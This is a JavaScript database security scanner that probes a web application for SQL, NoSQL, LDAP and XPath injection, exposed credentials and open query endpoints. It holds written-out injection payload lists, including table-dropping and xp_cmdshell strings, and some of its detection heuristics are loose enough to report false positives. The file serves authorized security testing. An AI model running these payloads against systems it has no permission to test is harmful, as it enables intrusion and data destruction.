const SecurityScanner = require('./security-scanner');
const crypto = require('crypto');

class DatabaseSecurityTester extends SecurityScanner {
  constructor(config = {}) {
    super(config);
    this.dbEndpoints = [];
    this.injectionPayloads = {
      sql: [],
      nosql: [],
      ldap: [],
      xpath: []
    };
    this.initializePayloads();
  }

  initializePayloads() {
    // SQL Injection payloads
    this.injectionPayloads.sql = [
      "' OR '1'='1",
      "' OR '1'='1' --",
      "' OR '1'='1' /*",
      "'; DROP TABLE users; --",
      "' UNION SELECT NULL,NULL,NULL --",
      "1' OR '1'='1",
      "admin'--",
      "admin' #",
      "admin'/*",
      "' OR 1=1#",
      "' OR 1=1--",
      "') OR '1'='1--",
      "') OR ('1'='1--",
      "' UNION SELECT username, password FROM users --",
      "' AND (SELECT COUNT(*) FROM users) > 0 --",
      "' OR (SELECT user FROM mysql.user LIMIT 1)='root' --",
      "'; EXEC xp_cmdshell('dir') --",
      "' UNION SELECT @@version --",
      "' OR SLEEP(5) --",
      "' OR BENCHMARK(5000000,MD5(1)) --"
    ];

    // NoSQL Injection payloads
    this.injectionPayloads.nosql = [
      '{"$gt":""}',
      '{"$ne":null}',
      '{"$regex":".*"}',
      '{"$where":"sleep(5000)"}',
      '{"$expr":{"$gt":["$field",""]}}',
      '; return {}',
      '{"$or":[{},{"a":"a"}]}',
      '{"$and":[{},{"a":"a"}]}',
      '{"username":{"$ne":""},"password":{"$ne":""}}',
      '{"$where":"this.username==\'admin\'"}',
      '{"$regex":"^.*"}',
      '{"$eval":"sleep(5000)"}',
      '{"$function":"function(){return sleep(5000)}"}',
      '{"user":{"$exists":true}}'
    ];

    // LDAP Injection payloads
    this.injectionPayloads.ldap = [
      '*',
      '*)',
      '*)(&',
      '*))%00',
      '*(|(mail=*))',
      '*(|(objectclass=*))',
      '*)(uid=*))(|(uid=*',
      '*)(|(cn=*))',
      '*))(|(objectclass=*',
      '*))(|(objectclass=*)(|(objectclass=*'
    ];

    // XPath Injection payloads
    this.injectionPayloads.xpath = [
      "' or '1'='1",
      "' or 1=1 or '1'='1",
      "x' or 1=1 or 'x'='y",
      "'] | //user/*[contains(*,'Admin')] | ['",
      "'] | //user[position()=1] | ['",
      "test' and count(//*[contains(local-name(),'password')])>0 and '1'='1",
      "'] | //password | ['",
      "test'] | //node()[contains(string(),'password')] | ['test"
    ];
  }

  async runDatabaseSecurityTest() {
    console.log('Starting comprehensive database security testing...');
    console.log(`Target: ${this.config.baseUrl}`);
    
    const testResults = {
      timestamp: new Date().toISOString(),
      target: this.config.baseUrl,
      testType: 'database_security_test',
      endpointsTested: [],
      vulnerabilities: [],
      injectionTests: {
        sql: [],
        nosql: [],
        ldap: [],
        xpath: []
      },
      summary: {
        totalTests: 0,
        vulnerabilitiesFound: 0,
        criticalIssues: 0,
        highIssues: 0,
        mediumIssues: 0
      }
    };

    try {
      // Phase 1: Database Endpoint Discovery
      console.log('\n=== Phase 1: Database Endpoint Discovery ===');
      await this.discoverDatabaseEndpoints();
      
      // Phase 2: SQL Injection Testing
      console.log('\n=== Phase 2: SQL Injection Testing ===');
      await this.testSQLInjection();
      
      // Phase 3: NoSQL Injection Testing
      console.log('\n=== Phase 3: NoSQL Injection Testing ===');
      await this.testNoSQLInjection();
      
      // Phase 4: LDAP Injection Testing
      console.log('\n=== Phase 4: LDAP Injection Testing ===');
      await this.testLDAPInjection();
      
      // Phase 5: XPath Injection Testing
      console.log('\n=== Phase 5: XPath Injection Testing ===');
      await this.testXPathInjection();
      
      // Phase 6: Database Configuration Testing
      console.log('\n=== Phase 6: Database Configuration Testing ===');
      await this.testDatabaseConfiguration();
      
      // Phase 7: Database Access Control Testing
      console.log('\n=== Phase 7: Database Access Control Testing ===');
      await this.testDatabaseAccessControl();

      testResults.endpointsTested = this.dbEndpoints;
      testResults.vulnerabilities = this.vulnerabilities;
      testResults.summary = this.generateDatabaseTestSummary();

      return testResults;
      
    } catch (error) {
      console.error('Database security test failed:', error);
      throw error;
    }
  }

  async discoverDatabaseEndpoints() {
    console.log('Discovering database-related endpoints...');
    
    const dbRelatedPaths = [
      '/api/users',
      '/api/search',
      '/api/query',
      '/api/data',
      '/api/reports',
      '/api/analytics',
      '/api/customers',
      '/api/orders',
      '/api/products',
      '/api/inventory',
      '/api/transactions',
      '/api/logs',
      '/api/audit',
      '/api/export',
      '/api/import',
      '/api/backup',
      '/api/restore',
      '/login',
      '/auth',
      '/register',
      '/forgot-password',
      '/reset-password'
    ];

    for (const path of dbRelatedPaths) {
      try {
        const response = await this.makeRequest(path);
        
        if (response.status !== 404) {
          this.dbEndpoints.push({
            path: path,
            method: 'GET',
            status: response.status,
            contentType: response.headers.get('content-type'),
            likelyDatabase: this.isLikelyDatabaseEndpoint(path, response)
          });
          
          // Test POST method for data modification endpoints
          if (this.isDataModificationEndpoint(path)) {
            await this.testEndpointMethod(path, 'POST');
          }
        }
        
      } catch (error) {
        // Endpoint doesn't exist
      }
    }

    console.log(`Discovered ${this.dbEndpoints.length} database-related endpoints`);
  }

  async testEndpointMethod(path, method) {
    try {
      const response = await this.makeRequest(path, { method });
      
      if (response.status !== 404 && response.status !== 405) {
        this.dbEndpoints.push({
          path: path,
          method: method,
          status: response.status,
          contentType: response.headers.get('content-type'),
          likelyDatabase: this.isLikelyDatabaseEndpoint(path, response)
        });
      }
      
    } catch (error) {
      // Method not supported
    }
  }

  isLikelyDatabaseEndpoint(path, response) {
    const dbIndicators = [
      'users', 'search', 'query', 'data', 'reports',
      'customers', 'orders', 'products', 'inventory'
    ];
    
    return dbIndicators.some(indicator => path.includes(indicator)) ||
           response.headers.get('content-type')?.includes('application/json');
  }

  isDataModificationEndpoint(path) {
    const modificationIndicators = [
      'users', 'register', 'login', 'orders', 'products',
      'customers', 'update', 'create', 'delete'
    ];
    
    return modificationIndicators.some(indicator => path.includes(indicator));
  }

  async testSQLInjection() {
    console.log('Testing SQL injection vulnerabilities...');
    
    const sqlTestResults = [];
    
    for (const endpoint of this.dbEndpoints) {
      for (const payload of this.injectionPayloads.sql) {
        const testResult = await this.testSQLPayload(endpoint, payload);
        sqlTestResults.push(testResult);
        
        if (testResult.vulnerable) {
          this.addVulnerability({
            type: 'SQL Injection',
            severity: this.getSQLInjectionSeverity(payload),
            description: `SQL injection vulnerability detected in ${endpoint.path}`,
            recommendation: 'Use parameterized queries and input validation',
            endpoint: endpoint.path,
            evidence: `Payload: ${payload.substring(0, 50)}...`,
            payload: payload,
            method: endpoint.method
          });
        }
      }
    }
    
    console.log(`SQL injection tests completed: ${sqlTestResults.length} tests performed`);
    return sqlTestResults;
  }

  async testSQLPayload(endpoint, payload) {
    const testMethods = ['GET', 'POST'];
    let vulnerable = false;
    let evidence = '';
    
    for (const method of testMethods) {
      try {
        let response;
        
        if (method === 'GET') {
          // Test as query parameter
          response = await this.makeRequest(`${endpoint.path}?id=${encodeURIComponent(payload)}`);
        } else {
          // Test as POST data
          response = await this.makeRequest(endpoint.path, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ id: payload, username: payload, email: payload })
          });
        }
        
        if (response.status === 200 || response.status === 500) {
          const responseText = await response.text();
          
          if (this.containsSQLError(responseText)) {
            vulnerable = true;
            evidence = `SQL error detected in ${method} response`;
            break;
          }
          
          // Time-based detection for blind SQL injection
          if (payload.includes('SLEEP') || payload.includes('BENCHMARK')) {
            const startTime = Date.now();
            await response.text();
            const duration = Date.now() - startTime;
            
            if (duration > 4000) { // 4+ second delay suggests time-based injection
              vulnerable = true;
              evidence = `Time-based SQL injection detected (${duration}ms delay)`;
              break;
            }
          }
        }
        
      } catch (error) {
        // Network errors might indicate successful injection
        if (error.code === 'ECONNRESET' || error.message.includes('timeout')) {
          vulnerable = true;
          evidence = `Connection disruption suggests SQL injection impact`;
        }
      }
    }
    
    return {
      endpoint: endpoint.path,
      payload: payload,
      vulnerable: vulnerable,
      evidence: evidence,
      testType: 'sql_injection'
    };
  }

  async testNoSQLInjection() {
    console.log('Testing NoSQL injection vulnerabilities...');
    
    const nosqlTestResults = [];
    
    for (const endpoint of this.dbEndpoints) {
      for (const payload of this.injectionPayloads.nosql) {
        const testResult = await this.testNoSQLPayload(endpoint, payload);
        nosqlTestResults.push(testResult);
        
        if (testResult.vulnerable) {
          this.addVulnerability({
            type: 'NoSQL Injection',
            severity: 'critical',
            description: `NoSQL injection vulnerability detected in ${endpoint.path}`,
            recommendation: 'Use parameterized queries and proper input validation for NoSQL operations',
            endpoint: endpoint.path,
            evidence: testResult.evidence,
            payload: payload,
            method: endpoint.method
          });
        }
      }
    }
    
    console.log(`NoSQL injection tests completed: ${nosqlTestResults.length} tests performed`);
    return nosqlTestResults;
  }

  async testNoSQLPayload(endpoint, payload) {
    let vulnerable = false;
    let evidence = '';
    
    try {
      // Test as JSON payload
      const response = await this.makeRequest(endpoint.path, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: payload
      });
      
      const responseText = await response.text();
      
      // Check for NoSQL error patterns
      if (this.containsNoSQLError(responseText)) {
        vulnerable = true;
        evidence = 'NoSQL error patterns detected in response';
      }
      
      // Check for successful bypass patterns
      if (this.containsNoSQLBypassIndicators(responseText)) {
        vulnerable = true;
        evidence = 'NoSQL authentication bypass indicators detected';
      }
      
      // Time-based detection
      if (payload.includes('sleep')) {
        const startTime = Date.now();
        await response.text();
        const duration = Date.now() - startTime;
        
        if (duration > 4000) {
          vulnerable = true;
          evidence = `Time-based NoSQL injection detected (${duration}ms delay)`;
        }
      }
      
    } catch (error) {
      if (error.message.includes('JSON') || error.message.includes('parse')) {
        // JSON parsing errors might indicate injection impact
        vulnerable = true;
        evidence = 'JSON parsing error suggests injection impact';
      }
    }
    
    return {
      endpoint: endpoint.path,
      payload: payload,
      vulnerable: vulnerable,
      evidence: evidence,
      testType: 'nosql_injection'
    };
  }

  async testLDAPInjection() {
    console.log('Testing LDAP injection vulnerabilities...');
    
    const ldapEndpoints = this.dbEndpoints.filter(ep => 
      ep.path.includes('auth') || ep.path.includes('login') || ep.path.includes('user')
    );
    
    for (const endpoint of ldapEndpoints) {
      for (const payload of this.injectionPayloads.ldap) {
        try {
          const response = await this.makeRequest(endpoint.path, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ username: payload, password: 'test' })
          });
          
          const responseText = await response.text();
          
          if (this.containsLDAPError(responseText) || response.status === 200) {
            this.addVulnerability({
              type: 'LDAP Injection',
              severity: 'high',
              description: `LDAP injection vulnerability detected in ${endpoint.path}`,
              recommendation: 'Implement proper LDAP query parameterization and input validation',
              endpoint: endpoint.path,
              evidence: `LDAP injection payload affected response: ${payload}`,
              payload: payload
            });
          }
          
        } catch (error) {
          // Network errors are acceptable
        }
      }
    }
  }

  async testXPathInjection() {
    console.log('Testing XPath injection vulnerabilities...');
    
    const xmlEndpoints = this.dbEndpoints.filter(ep => 
      ep.contentType?.includes('xml') || ep.path.includes('xml')
    );
    
    for (const endpoint of xmlEndpoints) {
      for (const payload of this.injectionPayloads.xpath) {
        try {
          const response = await this.makeRequest(endpoint.path, {
            method: 'POST',
            headers: { 'Content-Type': 'application/xml' },
            body: `<query><term>${payload}</term></query>`
          });
          
          const responseText = await response.text();
          
          if (this.containsXPathError(responseText)) {
            this.addVulnerability({
              type: 'XPath Injection',
              severity: 'high',
              description: `XPath injection vulnerability detected in ${endpoint.path}`,
              recommendation: 'Use parameterized XPath queries and input validation',
              endpoint: endpoint.path,
              evidence: `XPath injection payload affected response: ${payload}`,
              payload: payload
            });
          }
          
        } catch (error) {
          // Network errors are acceptable
        }
      }
    }
  }

  async testDatabaseConfiguration() {
    console.log('Testing database configuration security...');
    
    const configEndpoints = [
      '/api/db/config',
      '/api/database/status',
      '/api/db/health',
      '/api/config/database',
      '/api/system/db'
    ];
    
    for (const endpoint of configEndpoints) {
      try {
        const response = await this.makeRequest(endpoint);
        
        if (response.status === 200) {
          const responseText = await response.text();
          
          if (this.containsDatabaseCredentials(responseText)) {
            this.addVulnerability({
              type: 'Database Credential Exposure',
              severity: 'critical',
              description: 'Database credentials exposed via configuration endpoint',
              recommendation: 'Remove sensitive database information from public endpoints',
              endpoint: endpoint,
              evidence: 'Database connection details detected in response'
            });
          }
        }
        
      } catch (error) {
        // Endpoint doesn't exist
      }
    }
  }

  async testDatabaseAccessControl() {
    console.log('Testing database access control...');
    
    // Test for direct database access
    const dbAccessTests = [
      { path: '/api/db/query', payload: 'SELECT * FROM users' },
      { path: '/api/database/execute', payload: 'SHOW TABLES' },
      { path: '/api/sql', payload: 'SELECT version()' },
      { path: '/api/mongo/query', payload: 'db.users.find()' }
    ];
    
    for (const test of dbAccessTests) {
      try {
        const response = await this.makeRequest(test.path, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ query: test.payload })
        });
        
        if (response.status === 200) {
          this.addVulnerability({
            type: 'Direct Database Access',
            severity: 'critical',
            description: 'Direct database query execution allowed',
            recommendation: 'Remove direct database access endpoints and implement proper access controls',
            endpoint: test.path,
            evidence: `Direct query execution endpoint accessible: ${test.payload}`
          });
        }
        
      } catch (error) {
        // Endpoint doesn't exist - this is good
      }
    }
  }

  containsNoSQLError(text) {
    const patterns = [
      /mongodb.*error/i,
      /mongo.*exception/i,
      /bson.*error/i,
      /mongoose.*error/i,
      /\$where.*error/i,
      /aggregation.*error/i,
      /invalid.*query/i,
      /couchdb.*error/i,
      /elasticsearch.*error/i
    ];
    
    return patterns.some(pattern => pattern.test(text));
  }

  containsNoSQLBypassIndicators(text) {
    const indicators = [
      'user authenticated',
      'login successful',
      'access granted',
      'admin panel',
      'dashboard',
      'unauthorized access'
    ];
    
    return indicators.some(indicator => text.toLowerCase().includes(indicator));
  }

  containsLDAPError(text) {
    const patterns = [
      /ldap.*error/i,
      /invalid.*dn/i,
      /ldap.*bind/i,
      /ldap.*search/i,
      /active.*directory.*error/i,
      /ldaps?:\/\//i
    ];
    
    return patterns.some(pattern => pattern.test(text));
  }

  containsXPathError(text) {
    const patterns = [
      /xpath.*error/i,
      /invalid.*xpath/i,
      /xml.*parse.*error/i,
      /xpath.*syntax/i,
      /node.*not.*found/i
    ];
    
    return patterns.some(pattern => pattern.test(text));
  }

  containsDatabaseCredentials(text) {
    const patterns = [
      /database.*url.*:/i,
      /db.*connection.*string/i,
      /username.*password/i,
      /mongodb:\/\//i,
      /mysql:\/\//i,
      /postgresql:\/\//i,
      /oracle.*host/i,
      /sqlserver.*host/i
    ];
    
    return patterns.some(pattern => pattern.test(text));
  }

  getSQLInjectionSeverity(payload) {
    if (payload.includes('DROP') || payload.includes('DELETE') || payload.includes('xp_cmdshell')) {
      return 'critical';
    }
    if (payload.includes('UNION') || payload.includes('@@version') || payload.includes('SLEEP')) {
      return 'high';
    }
    return 'medium';
  }

  generateDatabaseTestSummary() {
    const vulnerabilities = this.vulnerabilities;
    
    return {
      totalTests: this.dbEndpoints.length * (
        this.injectionPayloads.sql.length + 
        this.injectionPayloads.nosql.length + 
        this.injectionPayloads.ldap.length + 
        this.injectionPayloads.xpath.length
      ),
      vulnerabilitiesFound: vulnerabilities.length,
      criticalIssues: vulnerabilities.filter(v => v.severity === 'critical').length,
      highIssues: vulnerabilities.filter(v => v.severity === 'high').length,
      mediumIssues: vulnerabilities.filter(v => v.severity === 'medium').length,
      endpointsTested: this.dbEndpoints.length,
      injectionTypesFound: [...new Set(vulnerabilities.map(v => v.type))],
      riskScore: this.calculateDatabaseRiskScore()
    };
  }

  calculateDatabaseRiskScore() {
    const vulnerabilities = this.vulnerabilities;
    const criticalCount = vulnerabilities.filter(v => v.severity === 'critical').length;
    const highCount = vulnerabilities.filter(v => v.severity === 'high').length;
    const mediumCount = vulnerabilities.filter(v => v.severity === 'medium').length;
    
    return (criticalCount * 10) + (highCount * 5) + (mediumCount * 2);
  }
}

// Run database security test if this file is executed directly
if (require.main === module) {
  const config = {
    baseUrl: process.env.DB_TEST_TARGET || 'http://localhost:3000',
    timeout: 15000
  };

  async function runDBSecTest() {
    const dbTester = new DatabaseSecurityTester(config);
    
    try {
      console.log('🗄️  DATABASE SECURITY TESTER');
      console.log('This tool performs comprehensive database security testing.');
      console.log('Only use on applications you own or have explicit permission to test.');
      console.log('Starting test in 3 seconds...\n');
      
      await new Promise(resolve => setTimeout(resolve, 3000));
      
      const results = await dbTester.runDatabaseSecurityTest();
      
      console.log('\n=== DATABASE SECURITY TEST RESULTS ===');
      console.log(`Endpoints Tested: ${results.summary.endpointsTested}`);
      console.log(`Total Tests Performed: ${results.summary.totalTests}`);
      console.log(`Vulnerabilities Found: ${results.summary.vulnerabilitiesFound}`);
      console.log(`Risk Score: ${results.summary.riskScore}`);
      console.log(`Critical Issues: ${results.summary.criticalIssues}`);
      console.log(`High Issues: ${results.summary.highIssues}`);
      console.log(`Medium Issues: ${results.summary.mediumIssues}`);
      console.log(`Injection Types Found: ${results.summary.injectionTypesFound.join(', ')}`);
      
      // Save detailed results
      const fs = require('fs').promises;
      const filename = `database-security-test-${Date.now()}.json`;
      await fs.writeFile(filename, JSON.stringify(results, null, 2));
      console.log(`\nDetailed report saved to: ${filename}`);
      
      // Exit with error code if critical vulnerabilities found
      const hasCriticalIssues = results.summary.criticalIssues > 0;
      process.exit(hasCriticalIssues ? 1 : 0);
      
    } catch (error) {
      console.error('Database security test failed:', error);
      process.exit(1);
    }
  }
  
  runDBSecTest();
}

module.exports = DatabaseSecurityTester;